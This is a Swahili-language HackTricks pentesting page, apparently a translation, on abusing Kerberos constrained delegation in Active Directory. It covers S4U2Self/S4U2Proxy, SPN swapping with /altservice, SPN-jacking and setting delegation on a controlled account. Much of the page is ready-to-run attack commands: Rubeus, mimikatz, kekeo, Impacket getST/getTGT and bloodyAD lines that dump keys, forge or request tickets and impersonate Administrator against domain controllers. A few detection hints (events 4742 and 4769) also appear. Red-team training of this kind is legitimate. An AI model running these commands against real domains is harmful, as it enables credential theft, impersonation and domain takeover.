# <span class="translation-source-anchor" id="constrained-delegation"></span>Uwakilishaji Wenye Vikwazo

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Uwakilishaji Wenye Vikwazo

Kwa kutumia hili, msimamizi wa Kikoa anaweza **kuruhusu** kompyuta **kuiga mtumiaji au kompyuta** dhidi ya **huduma** yoyote ya mashine.

- **Huduma kwa Mtumiaji yenyewe (_S4U2self_):** **Akaunti yoyote ya huduma inayomiliki SPN** kwa kawaida inaweza kupata TGS kwa yenyewe kwa niaba ya mtumiaji yeyote. Ikiwa akaunti pia ina [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) katika _userAccountControl_, TGS hiyo inaweza **kusambazwa mbele**, jambo linalofanya mpito wa itifaki kuwa muhimu moja kwa moja kwa **uwakilishaji wa kawaida wenye masharti**.
- **Huduma kwa Mtumiaji kupitia Wakala (_S4U2proxy_):** **Akaunti ya huduma** inaweza kupata TGS kwa niaba ya mtumiaji kwa SPN zilizoorodheshwa katika **msDS-AllowedToDelegateTo**. Tiketi ya ushahidi inayotumika katika S4U2Proxy lazima iwe tiketi **inayoweza kusambazwa mbele** kwa huduma inayowakilisha: ama tiketi halisi ya mteja-kwa-huduma iliyonaswa kutoka kwa mwathiriwa au iliyozalishwa kwa kutumia **S4U2Self + T2A4D**.

**Dokezo**: Ikiwa mtumiaji amewekwa alama ya ‘_Akaunti ni nyeti na haiwezi kuwakilishwa_’ katika AD, au ni mwanachama wa **Watumiaji Wanaolindwa**, kwa kawaida **hutaweza kuwaiga** kupitia uwakilishaji wenye masharti. Katika vikoa vya kisasa, pendelea nyenzo za **AES** badala ya dhana za kutumia RC4 pekee unapolenga akaunti zilizowezeshwa kwa uwakilishaji.

Hii inamaanisha kuwa ukihatarisha **hashi ya huduma** , unaweza **kuwaiga watumiaji** na kupata **ufikiaji** kwa niaba yao kwa **huduma** yoyote kwenye mashine zilizoonyeshwa (uwezekano wa **kupandisha marupurupu**).

Zaidi ya hayo, **hutapata ufikiaji wa huduma tu ambayo mtumiaji anaweza kuiwakilisha, bali pia wa huduma yoyote** kwa sababu SPN (jina la huduma lililoombwa) halikaguliwi (sehemu hii ya tiketi haijasimbwa kwa njia fiche/haina sahihi ya kidijitali). Kwa hiyo, ikiwa una ufikiaji wa **huduma ya CIFS** , unaweza pia kupata ufikiaji wa **huduma ya HOST** kwa kutumia alama ya `/altservice` katika Rubeus, kwa mfano. Udhaifu huohuo wa kubadilisha SPN hutumiwa vibaya na **Impacket getST -altservice** na zana nyingine.

Pia, kinachohitajika ili kutumia vibaya **DCSync** ni ufikiaji wa **huduma ya LDAP kwenye DC**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Dokezo kwa mwendeshaji:** usitegemee picha za skrini za **ADUC** au BloodHound pekee kwa ukaguzi wa **gMSA/sMSA** . Akaunti hizo mara nyingi hazionyeshi kichupo cha kawaida cha Uwakilishaji, kwa hiyo hesabu moja kwa moja sifa ghafi za **`userAccountControl`** na **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Uwakilishaji wenye mpito wa itifaki dhidi ya uwakilishaji wenye masharti wa Kerberos pekee

Ikiwa akaunti iliyoathiriwa ina **T2A4D**, kwa kawaida unaweza kukamilisha mnyororo mzima wa **`S4U2Self -> S4U2Proxy`** kwa kutumia tu ufunguo/TGT ya huduma.<sup>[[2]](#references)</sup>

Ikiwa ina **`msDS-AllowedToDelegateTo`** pekee (hali ya kawaida ya **"Tumia Kerberos pekee"** ), uwakilishaji bado unaweza kutumiwa vibaya, lakini tiketi ya ushahidi ya S4U2Proxy lazima iwe **tiketi inayoweza kusambazwa mbele ya mtumiaji-kwa-huduma** kwa huduma inayowakilisha. Njia moja ni kunasa TGS ya mwathiriwa kutoka **LSASS/ccache** na kuitumia katika hatua ya pili (`/tgs:` katika Rubeus). Tiketi ya S4U2Self **isiyoweza kusambazwa mbele** **haitoshi** kwa uwakilishaji wa kawaida wenye masharti; ikiwa hiyo ndiyo tiketi yako pekee ya ushahidi, angalia [Uwakilishaji Wenye Masharti Unaotegemea Rasilimali](resource-based-constrained-delegation.md) badala yake.<sup>[[2]](#references)</sup>

Njia nyingine ya masharti ni kutumia kwanza hatua ya [RBCD](resource-based-constrained-delegation.md) kuelekea huduma inayowakilisha: ikiwa itatoa tiketi **inayoweza kusambazwa mbele** kwa mtumiaji na huduma lengwa, tiketi hiyo inaweza kujaribiwa kama ushahidi kwa hatua inayofuata ya S4U2Proxy ya Kerberos pekee. Thibitisha alama za tiketi ya kwanza, SPN ya huduma inayowakilisha, orodha yake ya walengwa wanaoruhusiwa, na vizuizi vyovyote vya uwakilishaji wa mtumiaji; kudhibiti sifa ya RBCD pekee hakuthibitishi hatua ya pili.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Vidokezo kuhusu uwakilishaji wenye masharti wa vikoa tofauti (2025+)

Tangu **Windows Server 2012/2012 R2** , KDC inasaidia **uwakilishaji wenye vizuizi kati ya vikoa/misitu** kupitia viendelezi vya S4U2Proxy. Matoleo ya kisasa (Windows Server 2016–2025) yanaendelea kudumisha tabia hii na kuongeza SID mbili za PAC kuashiria mpito wa itifaki:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) mtumiaji anapothibitishwa kawaida.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) huduma inapodai utambulisho kupitia mpito wa itifaki.

Tarajia `SERVICE_ASSERTED_IDENTITY` ndani ya PAC wakati mpito wa itifaki unatumiwa kati ya vikoa, ikithibitisha kuwa hatua ya S4U2Proxy ilifaulu.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Zana za Impacket / Linux (altservice na S4U kamili)

Matoleo ya hivi karibuni ya Impacket (0.11.x+) yanaonyesha mnyororo uleule wa S4U na ubadilishaji wa SPN kama Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Ukipendelea kutengeneza ST ya mtumiaji kwanza (kwa mfano, ukiwa na heshi ya nje ya mtandao pekee), unganisha **ticketer.py** na **getST.py** kwa S4U2Proxy. `tgssub.py` pia ni muhimu ikiwa tayari una ccache inayofanya kazi na unahitaji tu kubadilisha aina ya huduma kwa seva pangishi hiyo hiyo. Tazama suala la Impacket lililo wazi #1713 kwa matatizo ya sasa (KRB_AP_ERR_MODIFIED wakati ST iliyoghushiwa hailingani na ufunguo wa SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: kuelekeza upya lengo la uwakilishaji wenye vizuizi

Uwakilishaji wa kawaida wenye vizuizi huidhinisha **mfuatano wa SPN** katika `msDS-AllowedToDelegateTo`, wala si SID ya lengo isiyoweza kubadilishwa. Wakati wa S4U2Proxy, KDC hutafuta akaunti inayomiliki SPN hiyo kwa sasa na kusimba tiketi ya huduma kwa kutumia ufunguo wa muda mrefu wa akaunti hiyo. Kwa hiyo, udhibiti wa akaunti inayowakilisha pamoja na `WriteSPN` kwenye akaunti nyingine ya huduma/kompyuta unaweza kuelekeza upya kizuizi cha uwakilishaji kisichobadilishwa bila `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Kuna aina mbili:<sup>[[5]](#references)</sup>

- **SPN-jacking ya Ghost:** SPN iliyoruhusiwa haina mmiliki kwa sababu mmiliki wake wa awali alifutwa, akapewa jina jipya, au SPN iliondolewa. Iongeze moja kwa moja kwenye akaunti lengwa unalotaka.
- **SPN-jacking ya moja kwa moja:** SPN bado inamilikiwa na akaunti chanzo. Uthibitishaji wa SPN rudufu kwa kawaida huzuia kuiandika kwenye lengwa, kwa hiyo `WriteSPN` inahitajika kwenye vitu vyote viwili: iondoe kwenye chanzo, iongeze kwenye lengo, pata tiketi, kisha urejeshe usajili wa awali.

Mtiririko wa Linux uliofupishwa hapa chini huhamisha SPN iliyoruhusiwa, huendesha S4U kama principal inayowakilisha iliyoathiriwa, na kubadilisha jina la huduma la tiketi kuwa huduma inayofaa kwenye lengo jipya.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` ni mbinu ya pili iliyo tofauti. Tiketi ya S4U2Proxy ilisimbwa kwa akaunti ambayo sasa inamiliki `$DELEGATED_SPN`; kwa kuwa jina la huduma la tiketi (`sname`) liko nje ya kiini cha tiketi kilichosimbwa, zana zinaweza kubadilisha aina nyingine ya huduma/jina la seva pangishi ambayo huduma yake hutumia ufunguo huohuo wa akaunti. SPN-jacking kwanza hubadilisha **ufunguo wa akaunti unaolinda** tiketi, huku ubadilishaji wa aina ya huduma hubadilisha **mahali tiketi hiyo inapowasilishwa**.<sup>[[5]](#references)[[6]](#references)</sup>

Kwa jacking ya moja kwa moja, rudisha nyuma mabadiliko hayo mawili ya LDAP mara tu baada ya kupata tiketi ili kuepuka kuathiri huduma halali. Kwenye DC zilizo na ukaguzi wa akaunti za kompyuta uliowezeshwa, tafuta tukio la Usalama **4742** ambapo `servicePrincipalName` imeondolewa kwenye kompyuta moja na kuongezwa kwa nyingine muda mfupi baadaye, hasa wakati jina la seva pangishi la SPN linatofautiana na `dNSHostName` ya lengwa. Linganisha na tukio la **4769**: S4U2Self huwasilisha akaunti ileile kama mteja/huduma, huku S4U2Proxy ikijaza **Huduma Zilizopitiwa**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Kusanidi uwakilishaji kwenye akaunti inayodhibitiwa

Njia hii inahitaji **ruhusa bora ya kuandika** kwenye sifa za uwakilishaji za akaunti ya kompyuta au huduma (kwa mfano, `GenericAll`, au `WriteDACL` ikifuatiwa na mabadiliko ya ACL) **na** haki ya mtumiaji ya `SeEnableDelegationPrivilege` kwa akaunti inayofanya mabadiliko ya LDAP. Microsoft inahitaji ruhusa hiyo wakati `msDS-AllowedToDelegateTo` inaporekebishwa; haki za udhibiti wa kitu pekee hazikwepi hitaji hilo. Kagua masharti yote mawili ya awali kabla ya kutumia mteja wa LDAP kama vile **bloodyAD** kuweka ugawaji wa ugawaji wa mpito wa itifaki.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Akaunti iliyopo ya kompyuta inaweza kuwa mgombea hata kama `ms-DS-MachineAccountQuota` ni sifuri; kiwango hicho kinaweka kikomo kwa njia chaguomsingi ya kuunda kompyuta mpya, si haki za kufikia kitu kilichopo. Ili kutumia ugawaji uliosanidiwa, unahitaji pia udhibiti wa ufunguo au nenosiri la akaunti inayokabidhi, jina kuu halali la huduma, na mtumiaji lengwa ambaye vitambulisho vyake vinaweza kukabidhiwa. Masharti haya na ufikiaji halisi wa saraka lazima vikaguliwe kando.

- Hatua ya 1: **Pata TGT ya huduma iliyoruhusiwa**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Kuna **njia nyingine za kupata tiketi ya TGT** au **RC4** au **AES256** bila kuwa SYSTEM kwenye kompyuta, kama vile Printer Bug na ugawaji usio na vizuizi, uelekezaji upya wa NTLM na matumizi mabaya ya Active Directory Certificate Service
>
> **Kuwa tu na tiketi hiyo ya TGT (au heshi yake) kunakuwezesha kutekeleza shambulio hili bila kuhatarisha kompyuta nzima.**

- Hatua ya 2: **Pata TGS ya huduma huku ukijifanya kuwa mtumiaji**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Maelezo zaidi kwenye ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) na [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Muhtasari wa Ugawaji Wenye Vizuizi wa Kerberos (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Matumizi Mabaya ya Ugawaji kwa Impacket (Sehemu ya 2): Ugawaji Wenye Vizuizi (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Ugawaji Wenye Vizuizi wa Kerberos (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Iliua Kikoa: Muhtasari wa Kerberos wa Mashambulizi (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: Kisa Adimu cha Matumizi Mabaya ya WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Maharamia](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
